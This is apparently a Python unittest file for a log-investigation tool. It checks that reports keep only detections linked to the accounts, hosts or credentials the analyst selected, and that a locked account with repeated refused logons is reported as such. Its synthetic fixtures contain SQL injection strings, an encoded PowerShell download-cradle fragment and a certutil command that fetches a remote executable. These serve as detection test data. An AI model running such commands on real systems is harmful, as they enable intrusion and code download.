"""The report is about the values the user selected (relevance.py), and an account that something keeps trying though
it is refused is told as that (lockout.py). Owner, 2026-12-22: an investigation of one locked account came back with
thousands of unrelated detections. Invented events only."""
import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from relevance_case import (  # noqa: E402
    T0, _ids_alert, _ingest_raw, _read_findings_sheet, _run_pipeline, _win_4624, _win_4625, _win_4688, _win_4740,
    _win_4767)

APP, WEB, DC = "app-01.corp.example", "web-01.corp.example", "dc-01.corp.example"
PW = "Ex4mple!Pass99"


def web(t, text, host=WEB):
    return {"_time": str(t), "index": "web", "sourcetype": "access", "host": host, "_raw": text}


class Case(unittest.TestCase):
    def report(self, seeds, rows, found=()):
        """(res, model, episodes, report text) of a case with these seeds and events."""
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.ed = ed = Path(tmp.name) / "case" / "entities"
        ed.mkdir(parents=True)
        (ed.parent / "investigation.json").write_text(json.dumps({"slug": "case", "name": "Case"}), encoding="utf-8")
        case = {"seeds": [{"slug": f"0{i}_x", **({"value": s} if isinstance(s, str) else s)}
                          for i, s in enumerate(seeds)]}
        (ed / "case.json").write_text(json.dumps(case), encoding="utf-8")
        if found:
            (ed / "credentials_found.json").write_text(json.dumps(list(found)), encoding="utf-8")
        by = {}
        for r in rows:
            by.setdefault((r["index"], r["sourcetype"]), []).append(r)
        for (idx, st), rs in by.items():
            _ingest_raw(ed, f"seeds/00_x/raw/{idx}__{st.replace(':', '_')}", idx, st, rs, case)
        self.res, self.model, self.wins, ep, self.snap, md = _run_pipeline(ed, title="Case")
        return self.res, self.model, ep, md

    def titles(self, ep):
        return sorted({s["f"]["title"] for e in ep["all"] for s in ([e["obj"]] if e["kind"] == "detection" else []) + e["inside"]})


class RelevanceTest(Case):
    NOISE = [_ids_alert(T0 + 60 * i, WEB, f"198.51.100.{i + 1}", "203.0.113.5", f"Probe {i}") for i in range(12)] + [
        web(T0 + 900, f'198.51.100.77 - bob "GET /a?id=1\' UNION SELECT 1,2-- HTTP/1.1" 200 5 host={WEB}'),
        _win_4688(T0 + 950, APP, "bob", "0x21", "0x11", "0x99", f"cmd.exe /c curl -u bob:{PW} https://api.example.com/x")]

    def test_other_peoples_activity_is_counted_and_kept_in_the_workbook(self):
        own = _win_4688(T0 + 100, APP, "alice", "0x20", "0x10", "0x98", "powershell.exe -enc SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAKQA=")
        res, model, ep, md = self.report(["alice"], [own, *self.NOISE])
        self.assertEqual({h for e in ep["all"] for s in [e["obj"]] + e["inside"] for h in s["hosts"]}, {APP})
        self.assertEqual(model["creds"], [])
        story = md.split("## Scope")[0]
        for theirs in ("bob", PW, "198.51.100.77", "Probe 3", "UNION"):
            self.assertNotIn(theirs, story)
        left = sum(res["left_out"].values())
        self.assertIn(f"{left:,} other detections in the same logs do not name alice", md)
        self.assertEqual(left + sum(f["relevance"] != "unrelated" for f in res["all_findings"]), len(res["all_findings"]))
        from voyager.analyzers import incident as inc
        inc.write_workbook(self.ed / "w.xlsx", res, self.wins, self.ed, snap=self.snap)
        cols, rows = _read_findings_sheet(self.ed / "w.xlsx")
        self.assertEqual(len(rows), len(res["all_findings"]))
        self.assertEqual(sum(r[cols.index("Relevance")] == "unrelated" for r in rows), left)

    def test_what_the_report_leaves_out_is_still_masked_in_the_digest(self):
        from voyager.sources import digest_inputs
        res, model, _, _ = self.report(["alice"], [
            _win_4624(T0, APP, "alice", "192.0.2.10", "ws-01"), _win_4624(T0 + 5, DC, "carol", "192.0.2.44", "ws-77"),
            *self.NOISE])
        parts = digest_inputs.incident_parts(self.ed, res, model, self.snap, T0)
        self.assertIn("carol", parts["accounts"])
        self.assertLessEqual({WEB, "ws-77", DC}, set(parts["hosts"]))

    def test_an_account_of_another_domain_is_another_account(self):
        def run(t, dom):
            r = _win_4688(t, APP, "alice", hex(t % 9999), "0x10", "0x98", f"cmd.exe /c certutil -urlcache -f http://198.51.100.9/{dom}.exe")
            r["_raw"] = r["_raw"].replace(">CORP<", f">{dom}<")
            return r
        _, _, ep, md = self.report(["CORP\\alice"], [run(T0, "CORP"), run(T0 + 60, "OTHER")])
        self.assertEqual(sum(s["f"]["count"] for e in ep["all"] for s in [e["obj"]] + e["inside"]
                             if s["f"]["rule"] == "web.cmd"), 1)
        self.assertNotIn("OTHER.exe", md.split("## Scope")[0])

    def test_a_longer_name_is_another_name(self):
        _, _, ep, _ = self.report(["alice"], [
            _win_4688(T0, APP, "alice2", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv"),
            web(T0 + 9, "192.0.2.1 - malice \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5")])
        self.assertEqual(ep["all"], [])

    def test_a_password_disclosed_for_the_account_keeps_its_uses_and_nobody_elses(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", f"cmd.exe /c curl -u alice:{PW} https://api.example.com/x"),
                web(T0 + 600, f"POST /login user=carol&password={PW}&x=1' UNION SELECT 1,2--"),
                web(T0 + 700, f"POST /login user=dave&password=Zz{PW}77&x=1' UNION SELECT 3,4--")]
        res, model, ep, _ = self.report(["alice", {"value": PW, "slug": "01_cred-1", "kind": "credential"}], rows)
        kept = {res["hits"][i]["t"] for i in res["own_hits"]}
        self.assertEqual(kept, {T0, T0 + 600})
        self.assertIn(PW, {r["value"] for r in model["creds"]})

    def test_a_shared_host_address_or_second_brings_nothing_in(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv & ping 198.51.100.9"),
                web(T0, "198.51.100.9 - bob \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5", host=APP)]
        res, _, ep, _ = self.report(["alice"], rows)
        self.assertNotIn("web.sqli", {f["rule"] for f in res["findings"]})
        self.assertIn("web.sqli", {f["rule"] for f in res["all_findings"]})

    def test_the_same_thing_again_is_one_episode_and_another_client_is_another(self):
        def sqli(t, ip):
            return web(t, f"{ip} - alice \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5")
        day = 86400
        _, _, ep, _ = self.report(["alice"], [sqli(T0 + i * day // 2, "192.0.2.1") for i in range(5)])
        got = [s["f"] for e in ep["all"] for s in [e["obj"]] + e["inside"] if s["f"]["rule"] == "web.sqli"]
        self.assertEqual([(f["count"], f["t1"] - f["t0"]) for f in got], [(5, 2 * day)])

    def test_two_selected_values_each_keep_their_own(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv"),
                web(T0 + 60, "203.0.113.66 - - \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5"), *self.NOISE]
        _, _, ep, _ = self.report(["alice", "203.0.113.66"], rows)
        self.assertEqual({k for e in ep["all"] for k in e["keyed_by"]}, {"alice", "203.0.113.66"})
        self.assertNotIn("IDS alert", self.titles(ep))

    def test_a_case_with_no_selected_value_keeps_everything(self):
        res, _, ep, _ = self.report([{"value": PW, "slug": "00_cred-1", "kind": "credential"}], self.NOISE)
        self.assertEqual(res["left_out"], {})
        self.assertIn("IDS alert", self.titles(ep))

    def test_a_selected_host_keeps_what_happened_on_it(self):
        _, _, ep, _ = self.report(["app-01"], self.NOISE)
        self.assertEqual({h for e in ep["all"] for s in [e["obj"]] + e["inside"] for h in s["hosts"]}, {APP})


class RefusedAccountTest(Case):
    def refused(self, n=30, step=15, start=T0 + 660, ip="192.0.2.10", ws="ws-01", acct="jdoe", code="0xc0000234"):
        return [_win_4625(start + i * step, APP, acct, ip, ws, code) for i in range(n)]

    def lead(self, rows, seeds=("jdoe",)):
        *_, md = self.report(list(seeds), rows)
        return (self.snap["behaviour"]["lead"] or {}).get("kind"), md

    def test_a_refused_account_something_keeps_trying_opens_the_report(self):
        kind, md = self.lead([_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), _win_4740(T0 + 600, DC, "jdoe", "ws-01"),
                              *self.refused(), *RelevanceTest.NOISE])
        self.assertEqual(kind, "refused_account")
        opening = md.split("## What happened")[1][:900]
        self.assertIn("The account jdoe is locked, and something keeps trying it: 30 refused logons", opening)
        self.assertIn("192.0.2.10 (ws-01) on app-01.corp.example (30, about every 15 s)", opening)
        self.assertNotIn("Password guessing", md)

    def test_wrong_passwords_until_the_lockout_are_guessing(self):
        kind, md = self.lead(self.refused(35, code="0xc000006a", start=T0) + [_win_4740(T0 + 600, DC, "jdoe", "ws-01")]
                             + self.refused())
        self.assertNotEqual(kind, "refused_account")
        self.assertIn("Password guessing", md)

    def test_a_logon_from_a_new_client_while_refused_is_not_explained_away(self):
        ok = _win_4624(T0 + 3000, APP, "jdoe", "203.0.113.9", "ws-99")
        rows = [_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), *self.refused()]
        self.assertNotEqual(self.lead([*rows, ok])[0], "refused_account")
        self.assertEqual(self.lead([*rows, _win_4767(T0 + 2900, DC, "jdoe"), ok])[0], "benign")

    def test_a_client_that_fails_against_many_accounts_is_not_one_saved_password(self):
        others = [r for a in ("a1", "a2", "a3") for r in self.refused(2, acct=a)]
        self.assertNotEqual(self.lead([*self.refused(), *others])[0], "refused_account")
        # another client's failures say nothing about this one
        elsewhere = [r for a in ("a1", "a2", "a3") for r in self.refused(2, acct=a, ip="192.0.2.99", ws="ws-9")]
        self.assertEqual(self.lead([*self.refused(), *elsewhere])[0], "refused_account")

    def test_two_accounts_are_judged_apart(self):
        rows = self.refused() + self.refused(35, code="0xc000006a", start=T0, acct="kate", ip="192.0.2.30", ws="ws-3") \
            + self.refused(acct="kate", ip="192.0.2.30", ws="ws-3")
        kind, md = self.lead(rows, ("jdoe", "kate"))
        self.assertEqual(kind, "refused_account")
        self.assertIn("The account jdoe is locked", md)
        self.assertNotIn("The account kate is locked", md)


if __name__ == "__main__":
    unittest.main()
